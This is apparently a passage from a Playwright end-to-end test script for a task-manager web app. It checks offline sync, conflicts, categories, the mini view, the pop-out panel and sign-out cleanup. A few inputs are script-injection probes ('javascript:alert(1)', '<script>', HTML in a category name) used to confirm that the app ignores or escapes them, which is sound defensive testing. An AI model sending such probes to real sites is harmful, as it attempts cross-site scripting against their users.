  await laptop.getByText('already changed on another device').waitFor()
  if (mock.db.completions.length !== 1 || mock.db.tasks.length !== 1) throw new Error(`history ${mock.db.completions.length}, tasks ${mock.db.tasks.length}`)
  // The laptop refreshed itself: the stale occurrence is gone from its screen.
  await laptop.waitForFunction((d) => ![...document.querySelectorAll('.task-row')].some((r) => r.textContent.includes(d)), iso(0))
  await laptop.getByRole('button', { name: 'Later' }).click()
  await laptop.getByRole('button', { name: 'Monthly' }).click()
  await laptop.locator('.task-row', { hasText: iso(7) }).first().waitFor()
})

await scenario('Sign out clears the session from the device', async ({ page }) => {
  await boot(page)
  await page.getByRole('button', { name: 'Sign out' }).click()
  await page.getByRole('button', { name: 'Sign in with Google' }).waitFor()
  const keys = await page.evaluate(() => Object.keys(localStorage).filter((k) => k.startsWith('sb-') && localStorage.getItem(k)?.includes('access_token')))
  if (keys.length) throw new Error('token left behind: ' + keys)
  if (await page.getByText('Due today').count()) throw new Error('data still visible')
})

await scenario('Offline editing: changes apply now, queue in order, sync on reconnect', async ({ page, mock, ctx }) => {
  mock.seed([{ id: U(1), title: 'Existing', due_date: iso(0) }])
  await boot(page)
  mock.faults.offline = true
  await ctx.setOffline(true)
  await page.getByText("You're offline").waitFor()
  await newTask(page, { title: 'Made offline' })
  await page.getByText('Task added.', { exact: true }).waitFor()
  await row(page, 'Made offline').click()
  await page.getByRole('button', { name: 'Complete', exact: true }).click()
  await page.getByText('Completed.', { exact: true }).waitFor()
  await row(page, 'Existing').click()
  await page.getByRole('button', { name: 'Edit', exact: true }).click()
  await dlg(page).locator('input[type=text]').first().fill('Existing (edited offline)')
  await page.getByRole('button', { name: 'Save' }).click()
  await page.getByText('Task updated.').waitFor()
  await page.getByText('3 to sync').waitFor()
  if (mock.calls.apply !== 0) throw new Error('sent while offline')
  // Category changes need a connection and say so.
  await page.keyboard.press('Escape')
  await page.getByRole('button', { name: 'Categories' }).click()
  await page.getByRole('button', { name: 'Edit category Admin' }).click()
  await page.getByRole('button', { name: 'Save' }).click()
  await page.getByText('needs a connection').waitFor()
  await page.keyboard.press('Escape')
  mock.faults.offline = false
  await ctx.setOffline(false)
  await page.waitForFunction(() => !document.querySelector('.pending-chip'), null, { timeout: 15000 })
  const hist = mock.db.completions.map((c) => c.snapshot.title)
  const titles = mock.db.tasks.map((t) => t.title)
  if (mock.calls.apply !== 3 || hist.join() !== 'Made offline' || titles.join() !== 'Existing (edited offline)') throw new Error(JSON.stringify({ calls: mock.calls.apply, hist, titles }))
})

await scenario('Offline conflict: a change that lost to another device is undone and reported', async ({ page, mock, ctx }) => {
  mock.seed([{ id: U(1), title: 'Contested', due_date: iso(0) }])
  await boot(page)
  mock.faults.offline = true
  await ctx.setOffline(true)
  await page.getByRole('button', { name: 'Complete “Contested”' }).first().click()
  await page.getByText('1 to sync').waitFor()
  mock.db.tasks = [] // meanwhile the phone deleted it
  mock.faults.offline = false
  await ctx.setOffline(false)
  await page.getByText(/couldn't be synced/).waitFor({ timeout: 15000 })
  await page.getByText(/Couldn't sync “complete “Contested””/).waitFor()
  if (mock.db.completions.length) throw new Error('conflicting change was applied')
})

await scenario('Sign out with unsynced changes asks first', async ({ page, mock, ctx }) => {
  await boot(page)
  mock.faults.offline = true
  await ctx.setOffline(true)
  await newTask(page, { title: 'Unsynced' })
  await page.getByText('1 to sync').waitFor()
  await page.getByRole('button', { name: 'Sign out' }).click()
  await page.getByText("haven't reached the server yet").waitFor()
  await page.getByRole('button', { name: 'Cancel' }).click()
  await page.getByText('1 to sync').waitFor()
})

await scenario('Live sync: a change on another device appears without refreshing', async ({ page, mock }) => {
  await boot(page)
  await page.waitForFunction(() => true)
  for (let i = 0; i < 50 && !mock.joined(); i++) await page.waitForTimeout(100)
  if (!mock.joined()) throw new Error('realtime channel never joined')
  // The phone adds a task directly in the database, then realtime says so.
  mock.db.tasks.push({ id: U(77), title: 'Added on phone', notes: '', priority: 3, category_id: mock.db.categories[0].id, ongoing: false, due_date: iso(0), checklist: [], parent_id: null, depth: 0, recurrence_every_n_days: null, recurrence_end_date: null, created_at: new Date().toISOString() })
  const t0 = Date.now()
  mock.pushChange('tasks')
  await row(page, 'Added on phone').waitFor({ timeout: 5000 })
  if (Date.now() - t0 > 3000) throw new Error('too slow: ' + (Date.now() - t0))
})

await scenario('Categories: rename, recolor, delete-with-move; history keeps old names', async ({ page, mock }) => {
  mock.seed([{ id: U(1), title: 'Lab task', due_date: iso(0), category_id: 'cat-1' }, { id: U(2), title: 'Done lab', due_date: iso(0), category_id: 'cat-1' }])
  await boot(page)
  await page.getByRole('button', { name: 'Complete “Done lab”' }).first().click()
  await page.getByText('Completed.', { exact: true }).waitFor()
  await page.getByRole('button', { name: 'Categories' }).click()
  await page.getByRole('button', { name: 'Edit category Core Lab' }).click()
  await dlg(page).getByLabel('Category name', { exact: true }).fill('mph')
  await page.getByRole('button', { name: 'Save' }).click()
  await page.getByText('“mph” already exists.').waitFor()
  await dlg(page).getByLabel('Category name', { exact: true }).fill('Research <i>lab</i>')
  await page.getByRole('radio', { name: 'Color #d6688f' }).click()
  await page.getByRole('button', { name: 'Save' }).click()
  await page.getByText('Category saved.').waitFor()
  const cat = mock.db.categories.find((c) => c.id === 'cat-1')
  if (cat.name !== 'Research <i>lab</i>' || cat.color !== '#d6688f') throw new Error(JSON.stringify(cat))
  // Delete it: its active task must be moved first.
  await page.getByRole('button', { name: 'Delete category Research <i>lab</i>' }).click()
  await page.getByText('Its 1 active task(s) will move').waitFor()
  await page.getByRole('button', { name: 'Move & delete' }).click()
  await page.getByText('Choose where its tasks should go.').waitFor()
  await dlg(page).getByLabel('Move tasks to').selectOption({ label: 'Admin' })
  await page.getByRole('button', { name: 'Move & delete' }).click()
  await page.getByText(/Moved 1 task\(s\) and deleted/).waitFor()
  if (mock.db.categories.some((c) => c.id === 'cat-1')) throw new Error('not deleted')
  if (mock.db.tasks.find((t) => t.id === U(1)).category_id !== 'cat-3') throw new Error('task not moved')
  if (await page.locator('i').count()) throw new Error('HTML rendered from category name')
  // History still shows the name at completion time, and restore asks for a category.
  await page.keyboard.press('Escape')
  await page.getByRole('button', { name: 'History' }).click()
  await page.getByRole('button', { name: 'Restore “Done lab”' }).click()
  await page.getByText('which has been deleted. Restore it into:').waitFor()
  await dlg(page).getByRole('button', { name: 'KFAM' }).click()
  await page.getByText('Restored.', { exact: true }).waitFor()
  if (mock.db.tasks.find((t) => t.title === 'Done lab').category_id !== 'cat-2') throw new Error('restored into wrong category')
})

await scenario('Move a task (with its subtask) under another parent, and back to top level', async ({ page, mock }) => {
  mock.seed([
    { id: U(1), title: 'Project', due_date: iso(10) },
    { id: U(2), title: 'Loose task', due_date: iso(5) },
    { id: U(3), title: 'Its step', due_date: iso(4), parent_id: U(2), depth: 1 },
    { id: U(4), title: 'Short deadline', due_date: iso(1) },
  ])
  await boot(page)
  await page.getByRole('button', { name: 'Weekly' }).click()
  await page.getByRole('button', { name: 'Monthly' }).click()
  await exactRow(page, 'Loose task').click()
  await page.getByRole('button', { name: 'Edit', exact: true }).click()
  // Not offered: itself or its own subtask.
  const opts = await dlg(page).getByLabel('Subtask of').locator('option').allTextContents()
  if (opts.some((o) => /Loose task|Its step/.test(o))) throw new Error('offered self/descendant: ' + opts)
  await dlg(page).getByLabel('Subtask of').selectOption({ label: `Short deadline (due ${iso(1)})` })
  await page.getByRole('button', { name: 'Save' }).click()
  await page.getByText(/can't be due after its parent/).waitFor()
  await dlg(page).getByLabel('Subtask of').selectOption({ label: `Project (due ${iso(10)})` })
  await page.getByRole('button', { name: 'Save' }).click()
  await page.getByText('Moved under “Project”.').waitFor()
  const t = (id) => mock.db.tasks.find((x) => x.id === id)
  if (t(U(2)).parent_id !== U(1) || t(U(2)).depth !== 1 || t(U(3)).depth !== 2) throw new Error(JSON.stringify([t(U(2)), t(U(3))]))
  await page.getByRole('button', { name: 'Edit', exact: true }).click()
  await dlg(page).getByLabel('Subtask of').selectOption('')
  await page.getByRole('button', { name: 'Save' }).click()
  await page.getByText('Moved to the top level.').waitFor()
  if (t(U(2)).parent_id !== null || t(U(2)).depth !== 0 || t(U(3)).depth !== 1) throw new Error('not moved back')
})

await scenario('Recurring subtask past its parent: next occurrence becomes top-level', async ({ page, mock }) => {
  mock.seed([
    { id: U(1), title: 'Semester', due_date: iso(2) },
    { id: U(2), title: 'Weekly reading', due_date: iso(0), parent_id: U(1), depth: 1, recurrence_every_n_days: 7 },
  ])
  await boot(page)
  await page.getByRole('button', { name: 'Complete “Weekly reading”' }).first().click()
  await page.getByText(`Completed — next due ${iso(7)}, as a top-level task (it's past “Semester”).`).waitFor()
  const next = mock.db.tasks.find((t) => t.title === 'Weekly reading')
  if (next.parent_id !== null || next.depth !== 0) throw new Error(JSON.stringify(next))
})

await scenario('Cold start offline: app opens from cache with queued changes, then syncs', async ({ page, mock, ctx }) => {
  mock.seed([{ id: U(1), title: 'Cached task', due_date: iso(0) }])
  await boot(page)
  await page.waitForFunction(() => navigator.serviceWorker?.ready.then(() => true))
  await page.reload() // let the service worker take control
  await page.getByText('Due today', { exact: true }).waitFor()
  mock.faults.offline = true
  await ctx.setOffline(true)
  await newTask(page, { title: 'Queued before closing' })
  await page.getByText('1 to sync').waitFor()
  await page.waitForTimeout(300) // let the cache write land
  await page.reload() // "closing and reopening the app" with no connection
  await row(page, 'Cached task').waitFor()
  await row(page, 'Queued before closing').waitFor()
  await page.getByText('1 to sync').waitFor()
  await page.getByText("You're offline").waitFor()
  mock.faults.offline = false
  await ctx.setOffline(false)
  await page.waitForFunction(() => !document.querySelector('.pending-chip'), null, { timeout: 15000 })
  if (!mock.db.tasks.some((t) => t.title === 'Queued before closing')) throw new Error('not synced')
}, { serviceWorker: true })

await scenario('A change made while offline changes are still syncing is never lost', async ({ page, mock, ctx }) => {
  await boot(page)
  mock.faults.offline = true
  await ctx.setOffline(true)
  await newTask(page, { title: 'Queued A' })
  await page.getByText('1 to sync').waitFor()
  mock.faults.offline = false
  mock.faults.slowMs = 2500 // server is slow: sync of A is in flight…
  await ctx.setOffline(false)
  await page.waitForTimeout(400)
  await newTask(page, { title: 'Added during sync B' }) // …while this is added
  await page.getByText('Task added.', { exact: true }).waitFor()
  await page.waitForFunction(() => !document.querySelector('.pending-chip'), null, { timeout: 20000 })
  const titles = mock.db.tasks.map((t) => t.title).sort()
  if (titles.join() !== 'Added during sync B,Queued A') throw new Error('lost a change: ' + titles)
})

await scenario('Live sync between two open devices (no refresh, no focus change)', async ({ page, mock, ctx }) => {
  mock.faults.realtimeAuto = true
  mock.seed([{ id: U(1), title: 'Shared task', due_date: iso(0) }])
  await boot(page)
  const laptop = await ctx.newPage()
  await laptop.route('http://mock.supabase.local/**', mock.handler)
  await laptop.routeWebSocket(/mock\.supabase\.local\/realtime/, mock.realtime)
  await laptop.goto(BASE)
  await laptop.getByText('Due today', { exact: true }).waitFor()
  await page.waitForTimeout(500) // both channels joined
  await page.getByRole('button', { name: 'Complete “Shared task”' }).first().click()
  await page.getByText('Completed.', { exact: true }).waitFor()
  await laptop.waitForFunction(() => ![...document.querySelectorAll('.task-row')].some((r) => r.textContent.includes('Shared task')), null, { timeout: 5000 })
  await newTask(laptop, { title: 'From laptop' })
  await row(page, 'From laptop').waitFor({ timeout: 5000 })
})

await scenario('Heavy offline use: 100 queued changes sync in order', async ({ page, mock, ctx }) => {
  await boot(page)
  mock.faults.offline = true
  await ctx.setOffline(true)
  for (let batch = 0; batch < 20; batch++) {
    await page.getByRole('button', { name: 'Add task', exact: true }).click()
    await page.getByRole('menuitem', { name: 'Quick add' }).click()
    for (let i = 1; i <= 5; i++) {
      await page.getByLabel(`Row ${i} title`).fill(`Bulk ${batch}-${i}`)
      await page.getByLabel(`Row ${i} due date`).fill(iso(i))
      await page.getByLabel(`Row ${i} category`).selectOption({ label: 'Admin' })
    }
    await page.getByRole('button', { name: 'Save all' }).click()
    await page.getByText('Added 5 tasks.').first().waitFor()
    await page.keyboard.press('Escape')
  }
  await page.getByText('20 to sync').waitFor()
  mock.faults.offline = false
  const t0 = Date.now()
  await ctx.setOffline(false)
  await page.waitForFunction(() => !document.querySelector('.pending-chip'), null, { timeout: 30000 })
  const took = Date.now() - t0
  if (mock.db.tasks.length !== 100) throw new Error('synced ' + mock.db.tasks.length)
  if (took > 15000) throw new Error('sync too slow: ' + took)
})

await scenario('Sign-out erases the device copy', async ({ page, mock }) => {
  mock.seed([{ id: U(1), title: 'Private thing', due_date: iso(0) }])
  await boot(page)
  await page.waitForTimeout(300)
  const dump = () => page.evaluate(() => new Promise((res) => {
    const req = indexedDB.open('horizon-tasks', 1)
    req.onsuccess = () => {
      const tx = req.result.transaction('kv', 'readonly')
      const all = tx.objectStore('kv').getAll()
      all.onsuccess = () => res(JSON.stringify(all.result))
    }
    req.onerror = () => res('')
  }))
  if (!(await dump()).includes('Private thing')) throw new Error('cache not written')
  if (/access_token|refresh_token/.test(await dump())) throw new Error('tokens in the cache')
  await page.getByRole('button', { name: 'Sign out' }).click()
  await page.getByRole('button', { name: 'Sign in with Google' }).waitFor()
  await page.waitForTimeout(300)
  if ((await dump()).includes('Private thing')) throw new Error('device copy survived sign-out')
})

await scenario('Home-screen shortcuts open the right screen; unknown values are ignored', async ({ page }) => {
  await page.goto(BASE + '?open=quickadd')
  await page.getByRole('dialog', { name: 'Quick add' }).waitFor()
  if (page.url().includes('open=')) throw new Error('shortcut param not cleaned')
  await page.goto(BASE + '?open=new')
  await page.getByRole('dialog', { name: 'New task' }).waitFor()
  await page.goto(BASE + '?open=daily')
  await page.locator('.tab-btn.active', { hasText: 'Daily' }).waitFor()
  await page.goto(BASE + '?open=javascript:alert(1)')
  await page.getByText('Due today', { exact: true }).waitFor()
  if (await dlg(page).count()) throw new Error('unknown shortcut opened something')
})

await scenario('Mini view: Today list, one-line add, complete (parents ask first), Full app', async ({ page, mock }) => {
  await page.addInitScript(() => Object.defineProperty(window, 'documentPictureInPicture', { value: undefined, configurable: true }))
  mock.seed([
    { id: U(1), title: 'Late thing', due_date: iso(-2) },
    { id: U(2), title: 'Due now', due_date: iso() },
    { id: U(3), title: 'Parent job', due_date: iso() },
    { id: U(4), title: 'Child step', due_date: iso(), parent_id: U(3), depth: 1 },
    { id: U(5), title: 'Next week', due_date: iso(6) },
  ])
  await page.goto(BASE + '?view=mini')
  await page.getByText('4 to do').waitFor()
  await page.getByText('1 overdue').waitFor()
  if (await dlg(page).count()) throw new Error('overdue popup covered the mini view')
  if (await page.locator('.mini-task', { hasText: 'Next week' }).count()) throw new Error('future task in mini view')
  if (await page.locator('.tabs').count()) throw new Error('full app chrome shown in mini view')
  // One-line add: due today, no category.
  await page.getByRole('textbox', { name: 'New task due today' }).fill('Quick one')
  await page.getByRole('button', { name: 'Add', exact: true }).click()
  await page.locator('.mini-task', { hasText: 'Quick one' }).waitFor()
  const added = mock.db.tasks.find((t) => t.title === 'Quick one')
  if (!added || added.due_date !== iso() || added.category_id !== null) throw new Error('mini add: ' + JSON.stringify(added))
  if (await page.getByRole('textbox', { name: 'New task due today' }).inputValue()) throw new Error('input not cleared')
  await page.getByRole('button', { name: 'Add', exact: true }).click()
  await page.getByText('Type a title first.').waitFor()
  // Complete a plain task.
  await page.getByRole('button', { name: 'Complete “Due now”' }).click()
  await page.getByText('Completed.').waitFor()
  if (mock.db.tasks.some((t) => t.id === U(2))) throw new Error('not completed')
  // A parent asks first, then completes its subtask too.
  const before = mock.calls.apply
  await page.getByRole('button', { name: 'Complete “Parent job”' }).click()
  await page.getByText('Also completes 1 open subtask.').waitFor()
  if (mock.calls.apply !== before) throw new Error('completed a parent without asking')
  await page.getByRole('button', { name: 'Complete all' }).click()
  await page.locator('.mini-task', { hasText: 'Parent job' }).waitFor({ state: 'detached' })
  if (mock.db.tasks.some((t) => t.id === U(3) || t.id === U(4))) throw new Error('parent/subtask not completed')
  // Reload keeps the mini view; Full app leaves it and cleans the address.
  await page.reload()
  await page.getByText('2 to do').waitFor()
  await page.getByRole('button', { name: 'Full app' }).click()
  await page.getByText('Due today', { exact: true }).waitFor()
  if (page.url().includes('view=')) throw new Error('view param not cleaned')
  // Clicking a task in the mini view opens it in the full app.
  await page.goto(BASE + '?view=mini')
  await page.locator('.mini-task', { hasText: 'Quick one' }).click()
  await page.getByRole('dialog').getByText('Quick one').first().waitFor()
  // Unknown view values are ignored; the manifest offers the Mini view shortcut.
  await page.goto(BASE + '?view=<script>')
  await page.getByText('Due today', { exact: true }).waitFor()
  const manifest = await (await page.request.get(BASE + 'manifest.webmanifest')).json()
  if (!manifest.shortcuts.some((x) => x.url === '?view=mini')) throw new Error('no Mini view shortcut')
})

await scenario('Mini view: save errors are shown, input kept', async ({ page, mock }) => {
  await page.addInitScript(() => Object.defineProperty(window, 'documentPictureInPicture', { value: undefined, configurable: true }))
  await page.goto(BASE + '?view=mini')
  await page.getByText('All clear for today.').waitFor()
  mock.faults.failWrite = 1
  await page.getByRole('textbox', { name: 'New task due today' }).fill('Will fail')
  await page.getByRole('button', { name: 'Add', exact: true }).click()
  await page.getByText(/Couldn't save/).waitFor()
  if ((await page.getByRole('textbox', { name: 'New task due today' }).inputValue()) !== 'Will fail') throw new Error('lost the typed title')
})

/** Stand-in for Document Picture-in-Picture: a real same-origin popup window. */
const fakePip = () => {
  const pip = {
    window: null,
    async requestWindow() {
      const w = window.open('', 'pip', 'width=360,height=520')
      this.window = w
      w.addEventListener('pagehide', () => { this.window = null })
      return w
    },
  }
  Object.defineProperty(window, 'documentPictureInPicture', { value: pip, configurable: true })
}

await scenario('Pop out: always-on-top panel shares live state with the app', async ({ page, mock, ctx }) => {
  await page.addInitScript(fakePip)
  mock.seed([{ id: U(1), title: 'Pip task', due_date: iso() }, { id: U(2), title: 'Other task', due_date: iso() }])
  await boot(page)
  const [pipPage] = await Promise.all([ctx.waitForEvent('page'), page.getByRole('button', { name: 'Pop out' }).click()])
  await pipPage.locator('.mini-task', { hasText: 'Pip task' }).waitFor()
  // Styles came along (dark theme, not browser defaults) and no full-app chrome.
  await pipPage.waitForFunction(() => getComputedStyle(document.body).backgroundColor === 'rgb(17, 19, 23)', null, { timeout: 5000 })
  if (await page.getByRole('button', { name: 'Pop out' }).count()) throw new Error('Pop out still offered while open')
  // Complete in the panel → the main window updates too.
  await pipPage.getByRole('button', { name: 'Complete “Pip task”' }).click()
  await page.waitForFunction(() => ![...document.querySelectorAll('.task-title')].some((e) => e.textContent === 'Pip task'))
  // Add in the panel → shows in the main window.
  await pipPage.getByRole('textbox', { name: 'New task due today' }).fill('From panel')
  await pipPage.getByRole('button', { name: 'Add', exact: true }).click()
  await page.locator('.task-title', { hasText: 'From panel' }).first().waitFor()
  // Opening a task from the panel shows it in the main window.
  await pipPage.locator('.mini-task', { hasText: 'Other task' }).click()
  await page.getByRole('dialog').getByText('Other task').first().waitFor()
  // Closing the panel offers Pop out again.
  await pipPage.close()
  await page.getByRole('button', { name: 'Pop out' }).waitFor()
})

await scenario('Mini view: the first click pops the panel out (and only pops out)', async ({ page, mock, ctx }) => {
  await page.addInitScript(fakePip)
  mock.seed([{ id: U(1), title: 'Stay open', due_date: iso() }])
  await page.goto(BASE + '?view=mini')
  await page.getByText('Click anywhere to pop out').waitFor()
  const [pipPage] = await Promise.all([ctx.waitForEvent('page'), page.getByRole('button', { name: 'Complete “Stay open”' }).click()])
  await pipPage.locator('.mini-task', { hasText: 'Stay open' }).waitFor()
  if (mock.calls.apply !== 0) throw new Error('the pop-out click also completed a task')
  await page.getByText('Click anywhere to pop out').waitFor({ state: 'detached' })
  // Later clicks act normally, and closing the panel doesn't re-arm it.
  await pipPage.close()
  await page.getByRole('button', { name: 'Pop out' }).waitFor()
  await page.getByRole('button', { name: 'Complete “Stay open”' }).click()
  await page.getByText('Completed.').waitFor()
  if (ctx.pages().length !== 1) throw new Error('popped out again')
  // A key press also pops it out, and still types.
  await page.goto(BASE + '?view=mini')
  await page.getByText('Click anywhere to pop out').waitFor()
  await page.getByRole('textbox', { name: 'New task due today' }).focus()
  const [p2] = await Promise.all([ctx.waitForEvent('page'), page.keyboard.press('x')])
  await p2.locator('.mini').waitFor()
  if ((await page.getByRole('textbox', { name: 'New task due today' }).inputValue()) !== 'x') throw new Error('key press was swallowed')
})

await scenario('Full app never pops out by itself', async ({ page, ctx }) => {
  await page.addInitScript(fakePip)
  await boot(page)
  await page.getByRole('button', { name: 'Daily' }).click()
  await page.waitForTimeout(300)
  if (ctx.pages().length !== 1) throw new Error('full app popped out')
  if (await page.getByText('Click anywhere to pop out').count()) throw new Error('hint in full app')
})

await scenario('Pop out is hidden where the browser can’t do it', async ({ page }) => {
  await page.addInitScript(() => Object.defineProperty(window, 'documentPictureInPicture', { value: undefined, configurable: true }))
  await boot(page)
  if (await page.getByRole('button', { name: 'Pop out' }).count()) throw new Error('offered Pop out without support')
})

await scenario('Taskbar badge = due today + overdue (installed app only)', async ({ page, mock }) => {
  await page.addInitScript(() => {
    window.__badge = []
    navigator.setAppBadge = (n) => { window.__badge.push(n); return Promise.resolve() }
    navigator.clearAppBadge = () => { window.__badge.push(0); return Promise.resolve() }
  })
  mock.seed([
    { id: U(1), title: 'Late', due_date: iso(-1) },
    { id: U(2), title: 'Today', due_date: iso() },
    { id: U(3), title: 'Later on', due_date: iso(3) },
  ])
  await page.goto(BASE)
  await page.waitForFunction(() => window.__badge.at(-1) === 2)
  await page.getByRole('button', { name: 'Close' }).last().click() // overdue popup
  await row(page, 'Today').getByRole('button', { name: /Complete/ }).click()
  await page.waitForFunction(() => window.__badge.at(-1) === 1)
  await row(page, 'Late').getByRole('button', { name: /Complete/ }).click()
  await page.waitForFunction(() => window.__badge.at(-1) === 0)
}, { standalone: true })

await scenario('Taskbar badge: not set in a normal browser tab; failures are shown', async ({ page, mock, ctx }) => {
  await page.addInitScript(() => {
    window.__badge = []
    navigator.setAppBadge = (n) => { window.__badge.push(n); return Promise.resolve() }
    navigator.clearAppBadge = () => Promise.resolve()
  })
  mock.seed([{ id: U(1), title: 'Today', due_date: iso() }])
  await boot(page)
  await page.waitForTimeout(300)
  if (await page.evaluate(() => window.__badge.length)) throw new Error('badge set outside the installed app')
  const p2 = await ctx.newPage()
  await p2.addInitScript(() => {
    navigator.setAppBadge = () => Promise.reject(new Error('badge broke'))
    navigator.clearAppBadge = () => Promise.resolve()
    const real = window.matchMedia.bind(window)
    window.matchMedia = (q) => (q === '(display-mode: standalone)' ? { matches: true, media: q, addEventListener() {}, removeEventListener() {} } : real(q))
  })
  await p2.goto(BASE)
  await p2.getByText("Couldn't update the taskbar badge: badge broke").waitFor()
})

await scenario('Install app: real prompt on Android/desktop Chrome', async ({ page }) => {
  await boot(page)
  if (await page.getByRole('button', { name: 'Install app' }).count()) throw new Error('shown before the browser offered install')
  await page.evaluate(() => {
    const e = new Event('beforeinstallprompt')
    e.prompt = () => { window.__prompted = true; return Promise.resolve() }
    e.userChoice = Promise.resolve({ outcome: 'accepted' })
    window.dispatchEvent(e)
  })
  await page.getByRole('button', { name: 'Install app' }).click()
  await page.waitForFunction(() => window.__prompted === true)
  await page.evaluate(() => window.dispatchEvent(new Event('appinstalled')))
  await page.waitForFunction(() => ![...document.querySelectorAll('button')].some((b) => b.textContent === 'Install app'))
})

const IPHONE = 'Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1'

await scenario('Install app on iPhone: shows the Add to Home Screen steps', async ({ page }) => {
  await boot(page)
  await page.getByRole('button', { name: 'Install app' }).click()
  await page.getByRole('dialog', { name: 'Add Horizon to your Home Screen' }).getByText('Add to Home Screen').first().waitFor()
  await page.getByRole('button', { name: 'Got it' }).click()
}, { userAgent: IPHONE })

await scenario('Already installed: no Install app link, even if the browser offers it', async ({ page }) => {
  await boot(page)
  await page.evaluate(() => {
    const e = new Event('beforeinstallprompt')
    e.prompt = () => Promise.resolve()
    e.userChoice = Promise.resolve({ outcome: 'accepted' })
    window.dispatchEvent(e)
  })
  await page.waitForTimeout(200)
  if (await page.getByRole('button', { name: 'Install app' }).count()) throw new Error('offered install inside the installed app')
}, { userAgent: IPHONE, standalone: true })

await browser.close()
for (const r of results) console.log(r.join('  '))
const passed = results.filter((r) => r[0] === 'PASS').length
console.log(`${passed}/${results.length} passed`)
process.exit(passed === results.length ? 0 : 1)
